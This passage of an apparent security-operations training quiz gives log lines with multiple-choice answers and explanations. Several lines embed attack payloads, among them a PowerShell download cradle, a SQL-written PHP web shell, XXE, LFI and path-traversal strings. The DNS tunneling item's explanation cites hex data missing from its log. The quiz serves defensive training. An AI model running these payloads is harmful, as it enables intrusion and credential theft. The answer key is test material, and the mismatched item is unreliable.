      source: "RADIUS / VPN Auth Log",
      log: `user=sarah.chen src_ip=73.140.22.101 location="Charlotte, NC" mfa=PUSH_APPROVED device_compliance=COMPLIANT status=SUCCESS`,
      options: [
        "Normal Compliant Remote Employee VPN Login",
        "Impossible Travel Credential Compromise",
        "MFA Push Bombing Attack",
        "Unmanaged Rogue Device Bypass"
      ],
      answer: "Normal Compliant Remote Employee VPN Login",
      why: "Single successful MFA login from an expected US residential IP on a compliant corporate device."
    },
    {
      source: "Apache Error / Access Log",
      log: `192.0.2.88 - - [20/Dec/2026:22:41:09 +0000] "POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1" 200 104 "-" "curl/7.88.1"`,
      options: [
        "Apache Path Traversal + Remote Code Execution (CVE-2021-41773)",
        "Normal CGI Form Submission",
        "Valid SSL Certificate Renewal",
        "Routine Sitemap Crawler"
      ],
      answer: "Apache Path Traversal + Remote Code Execution (CVE-2021-41773)",
      why: "URL-encoded '.%2e/' sequences reaching '/bin/sh' with HTTP 200 indicates successful Apache path traversal RCE."
    },
    {
      source: "Sysmon Event ID 11 (FileCreate)",
      log: `Image=C:\\Windows\\System32\\spoolsv.exe | TargetFilename=C:\\Windows\\System32\\spool\\drivers\\x64\\3\\evil_driver.dll`,
      options: [
        "PrintNightmare (CVE-2021-34527) Malicious Driver Drop",
        "Normal HP LaserJet Driver Installation",
        "Windows Defender Definition Update",
        "Edge Browser PDF Print Preview"
      ],
      answer: "PrintNightmare (CVE-2021-34527) Malicious Driver Drop",
      why: "The Print Spooler service ('spoolsv.exe') writing an unsigned/suspicious DLL into the spool drivers directory is the PrintNightmare exploit signature."
    },
    {
      source: "Linux /var/log/secure",
      log: `Dec 20 14:02:11 prod-web01 sudo: pam_unix(sudo:session): session opened for user root by deploy(uid=1001) COMMAND=/usr/bin/systemctl reload nginx`,
      options: [
        "Normal Authorized Service Configuration Reload",
        "Unauthorized Sudoers Privilege Escalation",
        "Kernel Module Rootkit Injection",
        "SSH Brute-Force Compromise"
      ],
      answer: "Normal Authorized Service Configuration Reload",
      why: "The 'deploy' user running 'systemctl reload nginx' via sudo is standard web server deployment activity."
    },
    {
      source: "Zeek HTTP Log",
      log: `id.orig_h=10.30.11.5 id.resp_h=93.184.216.34 method=POST uri=/gate.php user_agent="Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)" request_body_len=48210`,
      options: [
        "Malware C2 Data Exfiltration Using Spoofed Legacy IE6 User-Agent",
        "Normal Windows 11 Edge Browser Update",
        "Legitimate Zoom Telemetry Upload",
        "Standard NTP Time Sync"
      ],
      answer: "Malware C2 Data Exfiltration Using Spoofed Legacy IE6 User-Agent",
      why: "Hardcoded legacy Internet Explorer 6 (Windows XP) user-agents posting large payloads to '/gate.php' are classic trojan/stealer C2 patterns."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=CreateAccessKey | userIdentity.userName=admin-ops | requestParameters.userName=backup-svc | sourceIPAddress=10.0.4.22`,
      options: [
        "IAM Persistence by Creating Secondary API Keys on Another User",
        "Normal EC2 Instance Reboot",
        "S3 Bucket Website Hosting Enabled",
        "CloudWatch Metric Alarm Triggered"
      ],
      answer: "IAM Persistence by Creating Secondary API Keys on Another User",
      why: "Creating new programmatic access keys on an existing service user ('backup-svc') grants persistent API access if discovered late."
    },
    {
      source: "Windows Security Event Log (ID 4740)",
      log: `EventID=4740 | TargetUserName=m.davis | CallerComputerName=DC01 | Message="A user account was locked out."`,
      options: [
        "Account Lockout (From Mistyped Passwords or Brute-Force Spray)",
        "New Domain Admin Account Created",
        "Windows Firewall Service Stopped",
        "BitLocker Drive Decrypted"
      ],
      answer: "Account Lockout (From Mistyped Passwords or Brute-Force Spray)",
      why: "Event ID 4740 is generated whenever an Active Directory account exceeds failed login thresholds and locks out."
    },
    {
      source: "Firewall NAT / Egress Log",
      log: `SRC=10.10.2.55 DST=17.253.144.10 PROTO=UDP SPT=51820 DPT=123 ACTION=ALLOW BYTES=96`,
      options: [
        "Normal Network Time Protocol (NTP) Clock Sync",
        "Outbound DNS Tunneling",
        "RDP Brute-Force Attempt",
        "SMB Worm Propagation"
      ],
      answer: "Normal Network Time Protocol (NTP) Clock Sync",
      why: "A 96-byte UDP exchange to port 123 (Apple time server IP range) is standard clock synchronization."
    },
    {
      source: "Web Application Firewall (WAF)",
      log: `client_ip=104.21.44.12 method=GET uri=/api/fetch?url=http://169.254.169 status=403`,
      options: [
        "Blocked Server-Side Request Forgery (SSRF) Targeting AWS Metadata",
        "Normal Health Check Probe",
        "Cross-Site Scripting (XSS) Attempt",
        "Valid OAuth Token Refresh"
      ],
      answer: "Blocked Server-Side Request Forgery (SSRF) Targeting AWS Metadata",
      why: "Passing 'http://169.254.169...' in a URL parameter is an explicit attempt to steal AWS IAM role credentials via SSRF."
    },
    {
      source: "Sysmon Event ID 3 (NetworkConnect)",
      log: `Image=C:\\Windows\\System32\\notepad.exe | Protocol=tcp | SourceIp=10.15.8.21 | DestinationIp=185.199.108.153 | DestinationPort=443`,
      options: [
        "Process Injection / Hollowing (Notepad Making Outbound Network Connections)",
        "Normal Notepad Auto-Save to Local Disk",
        "Windows Calculator Currency Conversion",
        "Routine Print Spooler Discovery"
      ],
      answer: "Process Injection / Hollowing (Notepad Making Outbound Network Connections)",
      why: "Windows 'notepad.exe' has no built-in networking features; outbound HTTPS connections from notepad indicate injected shellcode."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 08:15:02 jump01 sshd[8821]: Accepted keyboard-interactive/pam for alex from 10.1.0.12 port 60122 ssh2`,
      options: [
        "Normal Authenticated SSH Jump-Host Login",
        "Anonymous FTP Bounce Attack",
        "Kernel Buffer Overflow",
        "Unauthenticated Telnet Access"
      ],
      answer: "Normal Authenticated SSH Jump-Host Login",
      why: "Standard PAM-authenticated SSH login from an internal management IP."
    },
    {
      source: "MySQL General Query Log",
      log: `2026-12-20T17:09:44.102Z 91 Query SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/shell.php'`,
      options: [
        "SQL Injection Writing a PHP Web Shell to Disk",
        "Normal Database Schema Migration",
        "Automated CSV Sales Report Export",
        "Routine Index Rebuild"
      ],
      answer: "SQL Injection Writing a PHP Web Shell to Disk",
      why: "Using MySQL 'INTO OUTFILE' to drop PHP 'system()' code inside '/var/www/html/' achieves remote code execution."
    },
    {
      source: "Windows Security Event Log (ID 4688)",
      log: `EventID=4688 | NewProcessName=C:\\Windows\\System32\\whoami.exe | ParentProcessName=C:\\xampp\\apache\\bin\\httpd.exe | CommandLine=whoami /all`,
      options: [
        "Web Server Compromise / Web Shell Post-Exploitation Enumeration",
        "Normal Apache Worker Thread Startup",
        "Windows Update Prerequisite Check",
        "User Opening Task Manager"
      ],
      answer: "Web Server Compromise / Web Shell Post-Exploitation Enumeration",
      why: "Apache ('httpd.exe') spawning 'whoami /all' is a classic indicator that an attacker has RCE on the web server."
    },
    {
      source: "DHCP Server Log",
      log: `Dec 20 09:04:12 dhcp01 dhcpd: DHCPACK on 10.20.14.118 to 3c:22:fb:91:04:aa (MacBook-Pro-Sales) via eth0`,
      options: [
        "Normal Corporate Laptop DHCP IP Lease Renewal",
        "Rogue DHCP Starvation Attack",
        "ARP Cache Poisoning Alert",
        "MAC Flooding Switch Crash"
      ],
      answer: "Normal Corporate Laptop DHCP IP Lease Renewal",
      why: "Single DHCPACK assigning an internal IP to a corporate MacBook is normal network operation."
    },
    {
      source: "Azure AD / Entra ID Sign-In Log",
      log: `User=cfo@company.com App="Microsoft Office 365" ClientApp="Legacy IMAP4" ConditionalAccess=Failure Status=50076 (MFA Required)`,
      options: [
        "Blocked Legacy Authentication Password Spray Attempt",
        "Normal Outlook Desktop Login",
        "Successful SharePoint File Sync",
        "Routine Password Expiration Notice"
      ],
      answer: "Blocked Legacy Authentication Password Spray Attempt",
      why: "Attackers target legacy protocols like IMAP4 because they don't support modern MFA prompts; Conditional Access blocked it."
    },
    {
      source: "Zeek SSL/TLS Log",
      log: `id.orig_h=10.10.9.33 id.resp_h=198.51.100.201 server_name=update-win-defender-cdn.xyz subject=CN=localhost issuer=CN=localhost`,
      options: [
        "Suspicious Self-Signed TLS Certificate on Newly Registered '.xyz' C2 Domain",
        "Official Microsoft Windows Update CDN Traffic",
        "Normal DigiCert Wildcard Validation",
        "Internal Intranet Load Balancer Health Check"
      ],
      answer: "Suspicious Self-Signed TLS Certificate on Newly Registered '.xyz' C2 Domain",
      why: "A self-signed certificate ('CN=localhost') masquerading as Windows Defender on a '.xyz' domain is classic C2 infrastructure."
    },
    {
      source: "Linux auditd Log",
      log: `type=PATH msg=audit(1734735001.90:1102): item=0 name="/etc/shadow" inode=262148 mode=0100640 ouid=0 ogid=42 syscall=257 comm="cat" uid=1004`,
      options: [
        "Non-Root User Attempting to Read /etc/shadow Password Hashes",
        "Normal User Changing Their Own SSH Key",
        "Systemd Boot Service Initialization",
        "Routine Apt Repository Sync"
      ],
      answer: "Non-Root User Attempting to Read /etc/shadow Password Hashes",
      why: "A regular user (uid=1004) invoking 'cat' on '/etc/shadow' indicates credential harvesting enumeration."
    },
    {
      source: "Kubernetes Pod Log",
      log: `2026-12-20T13:45:00Z INFO [payment-service] Processed transaction tx_991820 status=APPROVED latency=42ms`,
      options: [
        "Normal Application Transaction Telemetry",
        "Container Escape Syscall Violation",
        "Cryptominer Stratum Pool Connection",
        "API Rate-Limit DDoS Exhaustion"
      ],
      answer: "Normal Application Transaction Telemetry",
      why: "Standard microservice INFO log recording a normal 42ms payment approval."
    },
    {
      source: "Windows Security Event Log (ID 4728)",
      log: `EventID=4728 | SubjectUserName=CORP\\svc_web | MemberName=CN=temp_user,CN=Users,DC=corp,DC=local | TargetUserName=Domain Admins`,
      options: [
        "Unauthorized Privilege Escalation to Domain Admins",
        "Normal Helpdesk Printer Group Assignment",
        "Workstation Joining Domain During Imaging",
        "User Changing Their Display Name"
      ],
      answer: "Unauthorized Privilege Escalation to Domain Admins",
      why: "Event ID 4728 logs a user being added to a security-enabled global group—adding a temp user to 'Domain Admins' is critical."
    },
    {
      source: "DNS Query Log",
      log: `client=10.22.5.19 query=attacker-ns.com type=NULL`,
      options: [
        "Hex-Encoded DNS Tunneling Data Exfiltration",
        "Normal Reverse PTR IP Lookup",
        "Routine CDN Geo-DNS Routing",
        "Local mDNS Chromecast Discovery"
      ],
      answer: "Hex-Encoded DNS Tunneling Data Exfiltration",
      why: "Long hex-encoded subdomains ('4a7866...') paired with uncommon NULL DNS record queries indicate DNS tunneling."
    },
    {
      source: "Apache Access Log",
      log: `66.249.66.1 - - [20/Dec/2026:11:12:40 +0000] "GET /robots.txt HTTP/1.1" 200 128 "-" "Mozilla/5.0 (compatible; Googlebot/2.1; +http://google.com)"`,
      options: [
        "Normal Search Engine Crawler Indexing",
        "Aggressive SQLMap Automated Exploitation",
        "Directory Traversal Attack",
        "XML-RPC Amplification Attack"
      ],
      answer: "Normal Search Engine Crawler Indexing",
      why: "Verified Googlebot IP range (66.249.66.x) requesting '/robots.txt' is standard web indexing."
    },
    {
      source: "Sysmon Event ID 10 (ProcessAccess)",
      log: `SourceImage=C:\\Users\\Public\\mimikatz.exe | TargetImage=C:\\Windows\\System32\\lsass.exe | GrantedAccess=0x1010`,
      options: [
        "LSASS Memory Credential Dumping (Mimikatz)",
        "Normal Windows Task Manager Refresh",
        "Windows Defender Real-Time Scan",
        "Microsoft Teams Audio Device Check"
      ],
      answer: "LSASS Memory Credential Dumping (Mimikatz)",
      why: "Sysmon Event 10 showing a binary in C:\\Users\\Public opening LSASS with PROCESS_VM_READ (0x1010) is definitive credential dumping."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=ConsoleLogin | userIdentity.userName=root | responseElements.ConsoleLogin=Success | additionalEventData.MFAUsed=No | sourceIPAddress=41.203.72.19`,
      options: [
        "AWS Root Account Login Without MFA",
        "Normal EC2 Auto-Scaling Role Assumption",
        "Routine S3 Replication Sync",
        "Automated Lambda Scheduled Execution"
      ],
      answer: "AWS Root Account Login Without MFA",
      why: "Any root account console login—especially without MFA—is a critical security incident."
    },
    {
      source: "Firewall Traffic Log",
      log: `SRC=203.0.113.99 DST=10.0.1.50 PROTO=TCP SPT=41002 DPT=22,23,80,443,445,3389,8080 ACTION=DROP (7 ports in 0.1s)`,
      options: [
        "External Horizontal/Vertical Port Scan Blocked by Firewall",
        "Normal HTTPS Video Stream",
        "Internal Active Directory Replication",
        "Authorized Site-to-Site VPN Tunnel"
      ],
      answer: "External Horizontal/Vertical Port Scan Blocked by Firewall",
      why: "Rapid sequential SYN probes across common service ports within 100ms is an automated Nmap/Masscan port scan."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 16:50:11 web02 useradd[19204]: new user: name=support_svc, UID=0, GID=0, home=/tmp/.sys, shell=/bin/bash`,
      options: [
        "Rogue Root-Equivalent Backdoor User Creation (UID 0)",
        "Normal Package Installation Service Account",
        "Routine SSH Host Key Regeneration",
        "Standard Cron Log Cleanup"
      ],
      answer: "Rogue Root-Equivalent Backdoor User Creation (UID 0)",
      why: "Creating a user with UID=0 (root privileges) and a hidden home directory '/tmp/.sys' is a backdoor account."
    },
    {
      source: "Web Application Firewall (WAF)",
      log: `client_ip=89.248.165.40 method=POST uri=/api/xml body="<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><user>&xxe;</user>"`,
      options: [
        "XML External Entity (XXE) File Disclosure Attack",
        "Normal SOAP Address Validation",
        "Cross-Site Request Forgery (CSRF)",
        "Valid GraphQL Introspection Query"
      ],
      answer: "XML External Entity (XXE) File Disclosure Attack",
      why: "Defining an external SYSTEM entity pointing to 'file:///etc/passwd' is an XXE exploit payload."
    },
    {
      source: "Windows Security Event Log (ID 4624)",
      log: `EventID=4624 | AccountName=svc_backup | LogonType=10 | SourceNetworkAddress=185.156.73.54 | WorkstationName=WIN-ATTACKER`,
      options: [
        "Suspicious External Remote Desktop (RDP) Logon Using a Service Account",
        "Normal Local Console Login at Office Desk",
        "Scheduled Print Spooler Service Start",
        "Routine Group Policy Background Refresh"
      ],
      answer: "Suspicious External Remote Desktop (RDP) Logon Using a Service Account",
      why: "LogonType 10 is RemoteInteractive (RDP); service accounts should never log in interactively over RDP from external IPs."
    },
    {
      source: "GitHub Audit Log",
      log: `action=repo.access | actor=dev_contractor | repo=company/core-backend | visibility_from=private | visibility_to=public`,
      options: [
        "Private Source Code Repository Exposed Publicly",
        "Normal Pull Request Merge",
        "Dependabot Security Patch Applied",
        "GitHub Actions Cache Cleared"
      ],
      answer: "Private Source Code Repository Exposed Publicly",
      why: "Changing an internal private repository's visibility to 'public' exposes source code and commit history to the internet."
    },
    {
      source: "Proxy / Web Gateway Log",
      log: `user=k.patel src=10.14.2.88 method=CONNECT dst=githubusercontent.com status=200 bytes_in=14200 bytes_out=1200`,
      options: [
        "Normal Developer HTTPS Connection to GitHub Raw Content",
        "Inbound SMB Ransomware Worm",
        "ARP Spoofing Flood",
        "Local Privilege Escalation"
      ],
      answer: "Normal Developer HTTPS Connection to GitHub Raw Content",
      why: "Standard outbound HTTPS CONNECT tunnel to GitHub's raw content domain."
    },
    {
      source: "Windows PowerShell Operational Log (ID 4104)",
      log: `EventID=4104 | ScriptBlockText="IEX (New-Object Net.WebClient).DownloadString('http://198.51.100')"`,
      options: [
        "Fileless PowerShell Download Cradle Executing Remote Script in Memory",
        "Normal Windows Defender Signature Update",
        "Routine Active Directory Password Policy Query",
        "Exchange Mailbox Quota Report"
      ],
      answer: "Fileless PowerShell Download Cradle Executing Remote Script in Memory",
      why: "'IEX (New-Object Net.WebClient).DownloadString(...)' fetches and executes malicious PowerShell scripts directly in RAM."
    },
    {
      source: "Postfix Mail Server Log",
      log: `Dec 20 12:14:33 mail01 postfix/smtp[5512]: 8A91B20041: to=<user@partner.org>, relay=mx.partner.org[192.0.2.40]:25, status=sent (250 2.0.0 Ok: queued)`,
      options: [
        "Normal Outbound SMTP Email Delivery",
        "Open Mail Relay Spam Flood",
        "Inbound Spear-Phishing Attachment",
        "SMTP Buffer Overflow Crash"
      ],
      answer: "Normal Outbound SMTP Email Delivery",
      why: "Standard Postfix log showing a single outbound email accepted with SMTP 250 Ok."
    },
    {
      source: "AWS GuardDuty Finding",
      log: `Type: CryptoCurrency:EC2/BitcoinTool.B!DNS | InstanceId: i-0a1b2c3d4e5f67890 | Query: supportxmr.com`,
      options: [
        "Cryptojacking Malware Querying a Monero Mining Pool",
        "Normal AWS Route53 Health Check",
        "S3 Cross-Region Bucket Sync",
        "EC2 Spot Instance Termination Notice"
      ],
      answer: "Cryptojacking Malware Querying a Monero Mining Pool",
      why: "An EC2 instance resolving 'supportxmr.com' indicates unauthorized Monero cryptocurrency mining malware."
    },
    {
      source: "Suricata IDS Alert",
      log: `[**] [1:2010935:3] ET SCAN Suspicious inbound to MSSQL port 1433 [**] {TCP} 45.148.10.22:55190 -> 203.0.113.10:1433`,
      options: [
        "External Attacker Scanning for Exposed SQL Server Databases",
        "Normal Internal App-to-Database Query",
        "Routine DNS Zone Transfer",
        "Valid HTTPS TLS Handshake"
      ],
      answer: "External Attacker Scanning for Exposed SQL Server Databases",
      why: "External IP probing TCP port 1433 on your perimeter IP looking for internet-exposed MSSQL instances."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 19:02:44 app04 sudo: www-data : user NOT in sudoers ; TTY=pts/0 ; PWD=/var/www/html ; USER=root ; COMMAND=/bin/sh`,
      options: [
        "Compromised Web User (www-data) Attempting Sudo Privilege Escalation",
        "Normal System Administrator Maintenance",
        "Routine Nginx Worker Reload",
        "Automated Backup Cron Job"
      ],
      answer: "Compromised Web User (www-data) Attempting Sudo Privilege Escalation",
      why: "The web server user 'www-data' trying to run 'sudo /bin/sh' means an attacker got a shell on the web app and is testing sudo permissions."
    },
    {
      source: "Windows Security Event Log (ID 4697)",
      log: `EventID=4697 | ServiceName=PSEXESVC | ServiceFileName=%SystemRoot%\\PSEXESVC.exe | SubjectUserName=CORP\\compromised_admin`,
      options: [
        "Remote Execution / Lateral Movement via PsExec",
        "Normal Windows Print Spooler Startup",
        "Local Audio Driver Initialization",
        "Windows Update Orchestrator Task"
      ],
      answer: "Remote Execution / Lateral Movement via PsExec",
      why: "Event ID 4697 logs a new service installation; 'PSEXESVC' is the signature service created when running PsExec remotely."
    },
    {
      source: "Nginx Access Log",
      log: `10.0.5.12 - - [20/Dec/2026:14:30:00 +0000] "POST /api/v1/auth/refresh HTTP/1.1" 200 412 "-" "MobileApp/3.2.1 (iOS 19.1)"`,
      options: [
        "Normal Mobile App OAuth Token Refresh",
        "Credential Stuffing Botnet Attack",
        "Server-Side Template Injection",
        "Directory Traversal Exploit"
      ],
      answer: "Normal Mobile App OAuth Token Refresh",
      why: "Standard authenticated mobile client refreshing an access token with HTTP 200."
    },
    {
      source: "Zeek Conn Log",
      log: `id.orig_h=10.20.30.40 id.resp_h=185.234.219.11 id.resp_p=8080 proto=tcp duration=3600.02 orig_bytes=842109440 resp_bytes=12040`,
      options: [
        "Sustained 1-Hour Outbound Upload (~842 MB) to Unfamiliar External IP",
        "Normal Web Page Download",
        "Quick DNS Resolution",
        "NTP Clock Synchronization"
      ],
      answer: "Sustained 1-Hour Outbound Upload (~842 MB) to Unfamiliar External IP",
      why: "Massive asymmetric outbound byte count ('orig_bytes=842MB' vs 'resp_bytes=12KB') over a long session indicates data exfiltration."
    },
    {
      source: "Windows Security Event Log (ID 5145)",
      log: `EventID=5145 | ShareName=\\\\*\\ADMIN$ | RelativeTargetName=beacon.exe | SubjectUserName=CORP\\j.doe | SourceAddress=10.12.9.81`,
      options: [
        "Lateral Movement Staging Malware Binary onto Remote ADMIN$ Share",
        "Normal User Opening a Shared Word Document on \\\\fileserver\\docs",
        "Windows Defender Cloud Sync",
        "Printer Driver Auto-Download"
      ],
      answer: "Lateral Movement Staging Malware Binary onto Remote ADMIN$ Share",
      why: "Writing an executable ('beacon.exe') to the hidden administrative share 'ADMIN$' is classic lateral movement."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=PutBucketPublicAccessBlock | requestParameters.PublicAccessBlockConfiguration={"BlockPublicAcls":true,"BlockPublicPolicy":true}`,
      options: [
        "Benign Security Hardening Enabling S3 Public Access Block",
        "Attacker Making an S3 Bucket Publicly Readable",
        "Ransomware Deleting S3 Bucket Versions",
        "IAM Privilege Escalation"
      ],
      answer: "Benign Security Hardening Enabling S3 Public Access Block",
      why: "Setting 'BlockPublicAcls: true' and 'BlockPublicPolicy: true' is a defensive security action locking down an S3 bucket."
    },
    {
      source: "Apache Access Log",
      log: `94.102.61.18 - - [20/Dec/2026:05:19:22 +0000] "GET /index.php?page=php://filter/convert.base64-encode/resource=config.php HTTP/1.1" 200 3410`,
      options: [
        "Local File Inclusion (LFI) Using PHP Filter Wrapper to Steal Source Code",
        "Normal CSS Stylesheet Request",
        "Valid File Upload Confirmation",
        "Standard Search Engine Sitemap Fetch"
      ],
      answer: "Local File Inclusion (LFI) Using PHP Filter Wrapper to Steal Source Code",
      why: "Using 'php://filter/convert.base64-encode/resource=config.php' tricks vulnerable PHP apps into outputting base64-encoded database credentials."
    },
    {
      source: "Sysmon Event ID 13 (RegistryEvent)",
      log: `TargetObject=HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest\\UseLogonCredential | Details=DWORD (0x00000001)`,
      options: [
        "Enabling WDigest Cleartext Password Caching in LSASS Memory",
        "Enabling BitLocker TPM Protection",
        "Disabling SMBv1 Protocol",
        "Configuring Windows Update Active Hours"
      ],
      answer: "Enabling WDigest Cleartext Password Caching in LSASS Memory",
      why: "Setting 'UseLogonCredential=1' forces Windows to store plaintext passwords in memory so Mimikatz can extract them."
    },
    {
      source: "Kubernetes API Server Log",
      log: `verb=get resource=secrets namespace=production user=system:serviceaccount:frontend:default responseStatus=403`,
      options: [
        "RBAC Blocked Unauthorized Pod Attempt to Read Production Secrets",
        "Normal Ingress Controller TLS Handshake",
        "Successful Horizontal Pod Autoscaling",
        "Routine Node Disk Garbage Collection"
      ],
      answer: "RBAC Blocked Unauthorized Pod Attempt to Read Production Secrets",
      why: "A frontend pod trying to list/get Secrets in the 'production' namespace (blocked with 403) signals post-compromise enumeration."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 10:11:05 db02 sshd[4410]: pam_unix(sshd:session): session closed for user backup_bot`,
      options: [
        "Normal SSH Session Termination",
        "SSH Daemon Segfault Crash",
        "Active Reverse Shell Establishment",
        "Brute-Force Account Lockout"
      ],
      answer: "Normal SSH Session Termination",
      why: "Routine log entry recording an automated backup account cleanly closing its SSH session."
    },
    {
      source: "Web Application Firewall (WAF)",
      log: `client_ip=185.191.171.9 method=GET uri=/search?q={{7*7}} response_body_snippet="Results for: 49"`,
      options: [
        "Successful Server-Side Template Injection (SSTI) Probe",
        "Normal Arithmetic Calculator Search",
        "Blocked SQL Injection Attempt",
        "Valid JSON API Response"
      ],
      answer: "Successful Server-Side Template Injection (SSTI) Probe",
      why: "The server evaluating '{{7*7}}' into '49' proves user input is being executed by the backend template engine."
    },
    {
      source: "Windows Security Event Log (ID 4776)",
      log: `EventID=4776 | PackageName=MICROSOFT_AUTHENTICATION_PACKAGE_V1_0 | TargetUserName=admin | SourceWorkstation=KALI-VM | ErrorCode=0xC000006A`,
      options: [
        "NTLM Authentication Failure (Wrong Password) from Suspicious Hostname 'KALI-VM'",
        "Normal Domain Controller Group Policy Sync",
        "Successful SmartCard MFA Sign-In",
        "Routine BitLocker Key Rotation"
      ],
      answer: "NTLM Authentication Failure (Wrong Password) from Suspicious Hostname 'KALI-VM'",
      why: "Event ID 4776 with status 0xC000006A (bad password) originating from a workstation named 'KALI-VM' indicates active password guessing."
    },
    {
      source: "DNS Resolver Log",
      log: `client=10.18.1.44 query=digicert.com type=A response=93.184.220.29`,
      options: [
        "Normal TLS Certificate Revocation (OCSP) Check",
        "DGA Malware C2 Beacon",
        "DNS Amplification Attack",
        "Unauthorized Zone Transfer"
      ],
      answer: "Normal TLS Certificate Revocation (OCSP) Check",
      why: "Browsers and operating systems routinely query 'digicert.com' to verify TLS certificates aren't revoked."
    },
    {
      source: "Firewall Egress Log",
      log: `SRC=10.50.1.12 DST=198.51.100.230 PROTO=TCP SPT=51200 DPT=3333 ACTION=ALLOW BYTES=9840`,
      options: [
        "Cryptominer Connecting to Stratum Mining Pool Port (TCP 3333)",
        "Normal HTTPS Web Traffic",
        "Internal Kerberos Ticket Renewal",
        "Routine NTP Time Sync"
      ],
      answer: "Cryptominer Connecting to Stratum Mining Pool Port (TCP 3333)",
      why: "TCP port 3333 is the standard Stratum protocol port used by unauthorized crypto-miners."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=AuthorizeSecurityGroupIngress | requestParameters.ipPermissions={"fromPort":22,"toPort":22,"ipProtocol":"tcp","ipRanges":["0.0.0.0/0"]}`,
      options: [
        "Security Group Misconfiguration Exposing SSH (Port 22) to Entire Internet",
        "Normal Internal Load Balancer Health Check",
        "Enabling CloudFront HTTPS Redirect",
        "Closing Unused Firewall Ports"
      ],
      answer: "Security Group Misconfiguration Exposing SSH (Port 22) to Entire Internet",
      why: "Adding an ingress rule allowing '0.0.0.0/0' on TCP port 22 opens SSH administration directly to the public internet."
    },
    {
      source: "Sysmon Event ID 7 (ImageLoaded)",
      log: `Image=C:\\Program Files\\VendorApp\\app.exe | ImageLoaded=C:\\Program Files\\VendorApp\\version.dll | Signed=false`,
      options: [
        "DLL Search-Order Hijacking / Side-Loading Unsigned DLL",
        "Normal Signed Microsoft Windows Update",
        "Routine Printer Spooler Startup",
        "Chrome Browser Extension Update"
      ],
      answer: "DLL Search-Order Hijacking / Side-Loading Unsigned DLL",
      why: "An unsigned 'version.dll' loaded from an application folder instead of System32 is a classic DLL side-loading technique."
    },
    {
      source: "Nginx Access Log",
      log: `10.0.2.15 - - [20/Dec/2026:13:00:01 +0000] "GET /metrics HTTP/1.1" 200 18420 "-" "Prometheus/2.51.0"`,
      options: [
        "Normal Prometheus Monitoring Metrics Scrape",
        "Automated Nikto Vulnerability Scan",
        "SQL Injection Data Dump",
        "Slowloris Denial of Service"
      ],
      answer: "Normal Prometheus Monitoring Metrics Scrape",
      why: "Internal monitoring server ('Prometheus/2.51.0') scraping '/metrics' is routine observability telemetry."
    },
    {
      source: "Windows Security Event Log (ID 4722)",
      log: `EventID=4722 | TargetUserName=Guest | SubjectUserName=CORP\\iis_svc | Message="A user account was enabled."`,
      options: [
        "Suspicious Re-Enabling of Built-In Guest Account by Service Principal",
        "Normal Employee Password Reset",
        "Workstation Reboot After Patching",
        "New BitLocker PIN Configured"
      ],
      answer: "Suspicious Re-Enabling of Built-In Guest Account by Service Principal",
      why: "Event ID 4722 logs an account being enabled; re-enabling the built-in Guest account via a web service account is a persistence tactic."
    },
    {
      source: "Linux auditd Log",
      log: `type=SYSCALL msg=audit(1734739910.44:2210): comm="chmod" a0="4755" a1="/tmp/.hidden_bash" uid=0`,
      options: [
        "Setting SUID Bit (4755) on Hidden Binary for Privilege Escalation Persistence",
        "Normal Log File Rotation",
        "Routine Package Manager Cache Cleanup",
        "Standard Systemd Service Reload"
      ],
      answer: "Setting SUID Bit (4755) on Hidden Binary for Privilege Escalation Persistence",
      why: "Running 'chmod 4755' sets the SUID bit so any low-privilege user running '/tmp/.hidden_bash' executes it as root."
    },
    {
      source: "Okta System Log",
      log: `eventType=user.mfa.factor.activate | actor=j.smith@company.com | target=SMS_FACTOR | client.ipAddress=185.220.101.99 | outcome=SUCCESS`,
      options: [
        "Attacker Registering Rogue MFA Factor After Credential Compromise",
        "Normal Password Expiration Notification",
        "Routine SSO App Tile Click",
        "Automated HR Offboarding Sync"
      ],
      answer: "Attacker Registering Rogue MFA Factor After Credential Compromise",
      why: "Once attackers phish a password, they immediately enroll their own MFA device to lock in persistent access."
    },
    {
      source: "DHCP / ARP Switch Security Log",
      log: `%SW_DAI-4-DHCP_SNOOPING_DENY: 1 Invalid ARPs (Req) on Gi1/0/14, vlan 10.([000c.29aa.11bb/10.10.10.1])`,
      options: [
        "Dynamic ARP Inspection Blocked ARP Spoofing Impersonating Default Gateway",
        "Normal Wi-Fi Roaming Handover",
        "Routine Spanning Tree Topology Change",
        "Valid IPv6 Neighbor Discovery"
      ],
      answer: "Dynamic ARP Inspection Blocked ARP Spoofing Impersonating Default Gateway",
      why: "A host on port Gi1/0/14 claiming to own the gateway IP (10.10.10.1) is an active ARP spoofing / MitM attempt."
    },
    {
      source: "Apache Access Log",
      log: `198.51.100.71 - - [20/Dec/2026:21:14:09 +0000] "POST /vendor/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1" 200 84`,
      options: [
        "Exploitation of Exposed PHPUnit RCE Vulnerability (CVE-2017-9841)",
        "Normal Composer Dependency Check",
        "Valid User Avatar Upload",
        "Routine Sitemap XML Fetch"
      ],
      answer: "Exploitation of Exposed PHPUnit RCE Vulnerability (CVE-2017-9841)",
      why: "HTTP 200 on POST requests to PHPUnit's 'eval-stdin.php' indicates arbitrary PHP code execution."
    },
    {
      source: "Windows Security Event Log (ID 4624)",
      log: `EventID=4624 | AccountName=ANONYMOUS LOGON | LogonType=3 | SourceNetworkAddress=10.10.5.91`,
      options: [
        "Null Session / Anonymous SMB Enumeration Probe",
        "Normal Interactive Desktop Sign-In",
        "Scheduled Windows Update Download",
        "Authenticated Kerberos Ticket Renewal"
      ],
      answer: "Null Session / Anonymous SMB Enumeration Probe",
      why: "Network logons as 'ANONYMOUS LOGON' indicate tools like enum4linux or CrackMapExec probing SMB shares."
    },
    {
      source: "Cloudflare WAF Event",
